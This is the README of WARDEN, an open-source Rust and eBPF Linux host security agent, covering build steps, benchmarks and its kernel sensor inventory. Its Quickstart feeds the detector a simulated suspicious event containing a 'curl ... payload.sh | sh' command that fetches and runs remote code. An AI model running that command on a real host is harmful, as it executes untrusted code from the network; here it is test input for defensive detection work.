# WARDEN

**Linux Host Security, Built for Deeper Visibility & Kernel-Level Defense.**

WARDEN is an open-source Linux host security agent built with **Rust and CO-RE eBPF** (`48` embedded kernel programs, `10` direct Cargo dependencies, `6.8 MB` stripped release binary, and `0` non-test `.unwrap()`/`panic!` calls). It collects host-level telemetry and analyzes activity across process execution, privileges, persistence, file integrity, taint lineage, and network behavior.

> **BETA CANDIDATE (`v0.1.0-beta.2`) — SOURCE-ONLY / OBSERVE-FIRST**
>
> WARDEN is under active hardening toward production qualification. Review the [known limitations](docs/release/WARDEN_FINAL_KNOWN_LIMITATIONS.md), [security boundaries](SECURITY.md), and [changelog](CHANGELOG.md) before evaluating or deploying it.

[![GitHub](https://img.shields.io/badge/GitHub-SITorch%2FWarden-181717?logo=github)](https://github.com/SITorch/Warden)
[![Version](https://img.shields.io/badge/Release-v0.1.0--beta.2-e0b748)](CHANGELOG.md)
[![Language](https://img.shields.io/badge/Rust%20%2B%20eBPF-48%20CO--RE%20Programs-orange)](README_TECHNICAL_REFERENCE.md)
[![Fuzzing](https://img.shields.io/badge/ASan%20Fuzzing-7.96M%20Execs%20%C2%B7%200%20Crashes-34d399)](fuzz/)
[![License](https://img.shields.io/badge/License-GPL--2.0--only-blue)](LICENSE)

![WARDEN Architecture](docs/assets/warden_architecture.png)

## Quickstart (Build & Deterministic Policy Simulator)

```bash
# Build stripped release binary (6.8 MB with 48 embedded eBPF programs)
cargo build --release --bin warden

# Inspect host readiness (kernel, BTF, cgroup v2) without loading BPF
./target/release/warden --config config/warden.example.toml --doctor

# Simulate how WARDEN judges a suspicious exec event deterministically
./target/release/warden --config config/warden.example.toml --explain exec \
  --event comm=curl --event exe=/usr/bin/curl --event uid=0 \
  --event cmdline="curl -s http://198.51.100.44/payload.sh | sh"
```

![WARDEN Live CLI Output](docs/assets/warden_cli_explain.png)

## Verified Benchmarks & Security Hardening

Measured live in `--release` mode on `Linux 6.12.105+ x86_64` (userspace engine micro-benchmarks + `libFuzzer` with AddressSanitizer and integer overflow checks across 8 targets):

![WARDEN Benchmarks and ASan Fuzzing](docs/assets/warden_benchmarks.png)

| Subsystem / Benchmark | Measured Latency | Throughput | Notes |
| :--- | :---: | :---: | :--- |
| `IocEngine::match_domain` | **12.8 ns/op** | **78.1M ops/s** | 1,000 loaded IOC entries |
| `IocEngine::match_ip` | **15.9 ns/op** | **63.0M ops/s** | 1,000 loaded IOC entries |
| `CustomRuleEngine::evaluate` | **38.6 ns/op** | **25.9M ops/s** | Built-in behavioral rule pack |
| `parse_elf_build_id` | **41.7 ns/op** | **24.0M ops/s** | Real stripped ELF binary |
| `DNS Wire DPI Parser` | **88.1 ns/op** | **11.3M ops/s** | Zero-copy wire metadata |
| `TaintTracker` (4-step lifecycle) | **204.8 ns/op** | **4.88M ops/s** | Mark → fork → connect → exit |
| `K8s Cgroup Context Parser` | **318.1 ns/op** | **3.14M ops/s** | Zero-syscall Pod UID extraction |
| `TLS ClientHello DPI` | **612.1 ns/op** | **1.63M ops/s** | SNI / JA4 wire extraction |
| **ASan + Overflow Fuzzing** | **7,965,359 execs** | **8 fuzz targets** | **0 crashes · 0 panics · 0 OOM** |

*Note: These benchmarks measure WARDEN's Rust userspace engines and fuzzing harnesses. Live kernel eBPF syscall overhead depends on host kernel version and workload; see [known limitations](docs/release/WARDEN_FINAL_KNOWN_LIMITATIONS.md).*

## What WARDEN Focuses On

| Area | Focus |
| :--- | :--- |
| **Process & Taint Activity** | Process execution, lineage tracking (`fork`/`exit`), zero-content taint propagation, and self-tamper detection |
| **Privilege Activity** | `commit_creds`, `set*id` LSM probes, anonymous RWX `mmap`/`mprotect` staging (`T1055`/`T1620`) |
| **Network & Wire Plane** | `cgroup/sock_addr` egress, `cgroup_skb` DNS/TLS/QUIC metadata tap, optional line-rate `XDP` shield & SYNPROXY |
| **File & Host Integrity** | 7 `BPF-LSM` file guards (`-EPERM` when armed), persistence monitoring, ELF Build-ID provenance, monotonic SHA-256 audit chain |
| **Kernel & Containers** | Kernel module / eBPF load monitoring, `move_mount` escapes, zero-syscall K8s/containerd/Docker cgroup attribution |

<details>
<summary><strong>Advanced: kernel sensor inventory and capability boundaries (48 programs)</strong></summary>

The following inventory names the 48 programs in the embedded eBPF object. It is intentionally kept separate from the introductory overview; the linked [technical reference](README_TECHNICAL_REFERENCE.md#what-it-detects-today) explains their behavior and limitations in detail.

| eBPF program | Output / finding |
|---|---|
| `tp/sched/sched_process_exec` | `endpoint:process_creation` |
| `tp/sched/sched_process_fork` | Real-time parent-to-child process lifecycle edge (internal lineage state) |
| `tp/sched/sched_process_exit` | Thread-group-leader exit marker (internal lifecycle state) |
| `tp/io_uring/io_uring_create` | `endpoint:bpf_load` (unexpected io_uring ring creation, `T1014`/`T1106`; common runtimes are cleared only by a verified executable, not by `comm`) |
| `kprobe/security_file_mprotect` | `endpoint:process_creation` (anonymous `PROT_EXEC` / `W^X` guard, `T1055`/`T1620`) |
| `kprobe/security_mmap_file` | `endpoint:process_creation` (anonymous `mmap(PROT_WRITE\|PROT_EXEC)` staging guard, `T1055`/`T1620`) |
| `kprobe/security_task_kill` | `endpoint:self_tamper` |
| `kprobe/security_ptrace_access_check` | `endpoint:self_tamper` |
| `kprobe/security_socket_connect` | `endpoint:network_connect` |
| `kprobe/security_socket_listen` | `endpoint:listen` |
| `kprobe/__inet_stream_connect` | Feeds the connect-outcome pair; emits no record by itself |
| `kretprobe/__inet_stream_connect` | Egress-verdict journal record; no `endpoint:*` finding |
| `kprobe/inet_accept` | Feeds the accepted-flow pair; emits no record by itself |
| `kretprobe/inet_accept` | Accepted-flow journal record; no `endpoint:*` finding |
| `fexit/tcp_sendmsg` | Periodic network-volume journal record |
| `fexit/tcp_cleanup_rbuf` | Periodic network-volume journal record |
| `fexit/udp_sendmsg` | Periodic network-volume journal record |
| `fexit/udp_recvmsg` | Periodic network-volume journal record |
| `fexit/udpv6_sendmsg` | Periodic network-volume journal record |
| `fexit/udpv6_recvmsg` | Periodic network-volume journal record |
| `cgroup/connect4` | Optional egress gate; journal and kernel statistics, no `endpoint:*` finding |
| `cgroup/connect6` | Optional egress gate; journal and kernel statistics, no `endpoint:*` finding |
| `cgroup/sendmsg4` | Optional egress gate; journal and kernel statistics, no `endpoint:*` finding |
| `cgroup/sendmsg6` | Optional egress gate; journal and kernel statistics, no `endpoint:*` finding |
| `cgroup_skb/egress` | Optional Phase 1 V3 packet cutoff on established connections (`LPM_TRIE` CIDR + exact policy; double-gated by `arm = true` and `pkt_arm = true`) + outbound DNS/TLS/QUIC wire-header tap |
| `cgroup_skb/ingress` | Optional Phase 2 V3 inbound DNS response capture (`wire_meta_ring`) with `socket_cookie` process correlation and TTL-scoped DNS-pinned egress |
| `xdp` | Optional Phase 3 V3 line-rate XDP ingress shield (`warden_xdp_shield`, **disabled by default** via `[xdp] enabled = false` / `CFG_XDP_MODE = 0`): anti-lockout LPM allowlist, monotonic-TTL IPv4/IPv6 CIDR shun, LRU per-IP flood rate limiter, and dual-generation stateless IPv4 TCP SYNPROXY (`XDP_TX`) |
| `kprobe/commit_creds` | `endpoint:privilege_change` |
| `kprobe/security_task_fix_setuid` | `endpoint:privilege_change` (`set*id` LSM check entry — `WARDEN_CRED_ATTEMPT`) |
| `kretprobe/security_task_fix_setuid` | `endpoint:privilege_change` (`set*id` LSM check verdict — `WARDEN_CRED_ATTEMPT`) |
| `kprobe/security_task_fix_setgid` | `endpoint:privilege_change` (`setgid` LSM check entry — `WARDEN_CRED_ATTEMPT`) |
| `kretprobe/security_task_fix_setgid` | `endpoint:privilege_change` (`setgid` LSM check verdict — `WARDEN_CRED_ATTEMPT`) |
| `kprobe/security_task_fix_setgroups` | `endpoint:privilege_change` (`setgroups` LSM check entry — `WARDEN_CRED_ATTEMPT`) |
| `kretprobe/security_task_fix_setgroups` | `endpoint:privilege_change` (`setgroups` LSM check verdict — `WARDEN_CRED_ATTEMPT`) |
| `tp/module/module_load` | `endpoint:module_load` |
| `kprobe/security_bpf` | `endpoint:bpf_load` |
| `kprobe/security_sb_mount` | `endpoint:mount` |
| `kprobe/security_move_mount` | `endpoint:mount` (Linux 5.2+ `open_tree`/`move_mount` new mount API) |
| `kprobe/security_inode_create` | `endpoint:new_service` |
| `kprobe/security_inode_rename` | `endpoint:file_tamper` |
| `kprobe/security_inode_unlink` | `endpoint:file_tamper` |
| `lsm/file_open` | `endpoint:access_denied` |
| `lsm/file_permission` | `endpoint:access_denied` |
| `lsm/mmap_file` | `endpoint:access_denied` (guarded file-backed mappings) |
| `lsm/file_mprotect` | `endpoint:access_denied` (`mprotect()` privilege escalation on guarded mappings) |
| `lsm/inode_unlink` | `endpoint:access_denied` |
| `lsm/inode_rename` | `endpoint:access_denied` |
| `lsm/inode_setattr` | `endpoint:access_denied` |

**Important egress boundary:** WARDEN includes optional egress blocking hooks, but they are **disabled by default**. They attach only when `[egress] enabled = true` names an **isolated cgroup**. With `arm = false`, they operate in shadow mode and count what they would deny. Traffic is denied only when `arm = true` and an exact rule matches. Do not interpret the presence of these programs as an always-on network blocker.

Not every sensor produces an `endpoint:*` finding: some feed paired sensors, and others produce journal or statistics output only. The detailed technical reference describes these distinctions and the validation boundaries.

</details>

## Local-First Agent & Optional Fleet Control Plane

WARDEN runs **100% standalone** with zero external dependencies. For multi-server fleets requiring a central **Attack Graph**, sub-2s **Fleet XDP Micro-Shunning**, **Ed25519 Signed Policy Rollouts**, **Per-Node mTLS PKI**, and **Telegram/Slack/Webhook Routing**, connect agents to **[Warden Cloud](https://wardencloud.org)** (`src/cloud_sync.rs` · [ingest contract](docs/CLOUD_INGEST_CONTRACT.md)).

## Documentation & Project Status

- **Release Stage:** Beta Candidate (`v0.1.0-beta.2`, observe-first safe defaults)
- **Technical Reference & 48-Program Inventory:** [README_TECHNICAL_REFERENCE.md](README_TECHNICAL_REFERENCE.md)
- **Known Limitations & Qualification Boundaries:** [WARDEN_FINAL_KNOWN_LIMITATIONS.md](docs/release/WARDEN_FINAL_KNOWN_LIMITATIONS.md)
- **Security Policy & Vulnerability Reporting:** [SECURITY.md](SECURITY.md)
- **License:** `GPL-2.0-only` ([LICENSE](LICENSE))
